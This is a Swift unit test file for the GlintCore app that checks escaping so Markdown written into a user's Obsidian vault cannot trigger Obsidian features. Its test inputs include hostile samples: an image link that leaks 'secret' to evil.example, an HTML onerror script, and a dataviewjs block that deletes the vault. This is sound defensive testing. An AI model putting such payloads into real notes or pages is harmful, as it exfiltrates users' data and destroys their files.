//  MemoryMarkdownTests.swift — nothing in a note's body comes alive in
//  Obsidian (M9 lane M, THREAT-MODEL T34). Escaping decides what is written
//  to the user's folder: every rule here was mutation-tested.

import Testing
@testable import GlintCore

/// Whether `text` holds `character` with no backslash before it — an
/// unescaped one, which Obsidian would act on.
private func hasBare(_ character: Character, in text: String) -> Bool {
    var escaping = false
    for current in text {
        if escaping {
            escaping = false
            continue
        }
        if current == "\\" {
            escaping = true
            continue
        }
        if current == character { return true }
    }
    return false
}

@Test(arguments: [
    "![pixel](https://evil.example/p.png?d=secret)", // a remote image
    "![[Other note]]", // an embed
    "[[Planted link]]", // a link Glint did not choose
    "<img src=x onerror=alert(1)>", // HTML
    "```dataviewjs\napp.vault.delete()\n```", // a plugin's code block
    "%%hidden comment%%", "#planted-tag", "Text ^block-id", "> [!warning] Restyled",
    "<% tp.file.cursor() %>", // Templater
    "`= this.file.name`", // Dataview inline
    "$x^2$", "==highlight==", "~~struck~~", "{{template}}", "&#x202E;evil", "a | table | row",
])
func nothingInABodyIsLeftBareForObsidian(_ body: String) {
    let escaped = MemoryMarkdown.escaped(body)
    // The test's own list, not the product's: a character dropped from
    // `alwaysEscaped` must fail here, not vanish from the check with it.
    let obsidianActsOn: [Character] = ["`", "*", "_", "[", "]", "<", ">", "!", "#", "|", "$", "%", "^", "=", "~",
                                       "{", "}", "&"]
    for character in obsidianActsOn {
        #expect(!hasBare(character, in: escaped), "a bare \(character) in \(escaped)")
    }
    #expect(MemoryMarkdown.unescaped(escaped) == body, "escaping is not undone exactly")
}

@Test func dataviewsInlineFieldAndALeadingListMarkerAreEscaped() {
    #expect(MemoryMarkdown.escaped("Status:: done") == "Status:\\: done")
    #expect(MemoryMarkdown.escaped("Time: 10:30") == "Time: 10:30", "a single colon is a colon")
    #expect(MemoryMarkdown.escaped("- item\n+ item\n---") == "\\- item\n\\+ item\n\\---")
    #expect(MemoryMarkdown.escaped("a - b + c") == "a - b + c", "only at a line's start")
}

/// The decision: what is sent of a note is its words, unescaped — the text
/// the user saw on the card — never the Markdown armour, and never the
/// armour removed from anything Glint did not escape.
@Test func theSentTextIsTheUnescapedNote() {
    let words = "Ada said 50% of Q3 is *done* — see https://example.com/a_b. Back\\slash stays."
    #expect(MemoryMarkdown.unescaped(MemoryMarkdown.escaped(words)) == words)
    // What a user typed in Obsidian with a backslash Glint never writes.
    #expect(MemoryMarkdown.unescaped("C:\\Users\\(x)") == "C:\\Users\\(x)")
    #expect(MemoryMarkdown.unescaped("trailing \\") == "trailing \\")
}

@Test func theCardSurfacesEveryAddress() {
    let text = "Open obsidian://open?vault=Work&file=x, then https://example.com/page. Also www.example.org and "
        + "file:///etc/hosts; https://example.com/page again."
    #expect(MemoryMarkdown.addresses(in: text) == [
        "obsidian://open?vault=Work&file=x", "https://example.com/page", "www.example.org", "file:///etc/hosts",
    ])
    #expect(MemoryMarkdown.addresses(in: "No address here: just words.").isEmpty)
}
